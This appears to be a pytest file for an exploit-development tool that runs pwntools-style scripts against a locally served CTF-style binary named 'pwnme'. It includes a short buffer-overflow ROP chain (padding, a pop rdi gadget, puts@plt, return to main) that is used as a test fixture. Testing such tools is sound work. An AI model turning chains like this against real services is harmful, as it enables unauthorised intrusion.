"""Running the exploit script against the real target: a TCP service (a local one here, serving
the binary like a CTF box) and the binary on its own without a debugger; interactive afterwards."""

import os
import socket
import subprocess
import threading

import pytest

from .gdb_pty import RpcError

FIX = os.path.join(os.path.dirname(__file__), "..", "fixtures")

# ret2plt-ish chain on pwnme: puts("/bin/sh") through pop rdi; ret, then back to main.
CHAIN = '''sendlineafter(b"name: ", b"me")
sendlineafter(b"word: ", b"w")
recvuntil(b"payload:\\n")
pop_rdi = 0x4011aa
send(b"A"*40 + p64(pop_rdi) + p64(SHELL) + p64(PUTS) + p64(MAIN))
leak = recvline()
print("got", leak)
recvuntil(b"name: ")
'''


def serve(binary: str):
    """A one-connection TCP server that runs the binary on the socket (like socat/xinetd)."""
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(1)

    def run():
        conn, _ = srv.accept()
        p = subprocess.Popen([binary], stdin=conn, stdout=conn, stderr=conn)
        p.wait(timeout=30)
        conn.close()
        srv.close()
    threading.Thread(target=run, daemon=True).start()
    return srv.getsockname()[1]


def done(c, run, since):
    _, m = c.wait_note(lambda n: n["method"] == "remote.progress" and n["params"]["run"] == run and n["params"].get("status") == "done",
                       since=since, timeout=20)
    return m["params"]


def addrs(b):
    out = {}
    for name, expr in (("SHELL", "&shell"), ("PUTS", "'puts@plt'"), ("MAIN", "main")):
        out[name] = int(b.gdb.cmd(f"p/x (long){expr}").split("=")[1].split()[0], 16)
    return out


def test_remote_tcp_runs_the_script_and_stays_interactive(bridge):
    b = bridge("pwnme")
    c = b.client()
    a = addrs(b)
    port = serve(os.path.join(FIX, "pwnme"))
    code = "".join(f"{k} = {v:#x}\n" for k, v in a.items()) + CHAIN
    n = len(c.notes)
    r = c.call("remote.run", code=code, target={"kind": "tcp", "host": "127.0.0.1", "port": port})
    d = done(c, r["run"], n)
    assert d["ok"], d
    prints = "".join(m["params"]["text"] for m in c.notes[n:] if m["method"] == "remote.print")
    assert "got b'/bin/sh\\n'" in prints  # the chain ran on the real target and came back to main
    out = "".join(m["params"]["data"] for m in c.notes[n:] if m["method"] == "remote.output")
    assert "payload:" in out
    # The connection stays open: type into it.
    c.call("remote.send", data="typed\n")
    c.wait_note(lambda m: m["method"] == "remote.output" and "word: " in m["params"]["data"], since=n, timeout=10)
    assert c.call("remote.status")["open"]
    c.call("remote.stop")
    assert not c.call("remote.status")["open"]


def test_process_without_debugger_and_errors(bridge):
    b = bridge("pwnme")
    c = b.client()
    n = len(c.notes)
    r = c.call("remote.run", code='sendlineafter(b"name: ", b"me")\nx = recvuntil(b"word: ")\nx\ninteractive()\nnever = 1\n',
               target={"kind": "process"})
    assert r["pid"] and r["target"].endswith("(no debugger)")
    d = done(c, r["run"], n)
    assert d["ok"] and d.get("interactive")
    steps = [m["params"] for m in c.notes[n:] if m["method"] == "remote.progress" and m["params"].get("status") == "ok"]
    assert any(s.get("value") == "b'word: '" for s in steps) and not any(s["line"] == 5 for s in steps)
    c.call("remote.stop")
    # A line that uses gdb can't run against the real target.
    n = len(c.notes)
    r = c.call("remote.run", code="x = gdb.parse_and_eval('1')\n", target={"kind": "process"})
    assert not done(c, r["run"], n)["ok"]
    err = [m["params"] for m in c.notes[n:] if m["method"] == "remote.progress" and m["params"].get("status") == "error"]
    assert err and err[0]["line"] == 1 and "no debugger" in err[0]["error"]
    c.call("remote.stop")
    with pytest.raises(RpcError):
        c.call("remote.run", code="x=1", target={"kind": "tcp", "host": "127.0.0.1", "port": 1})
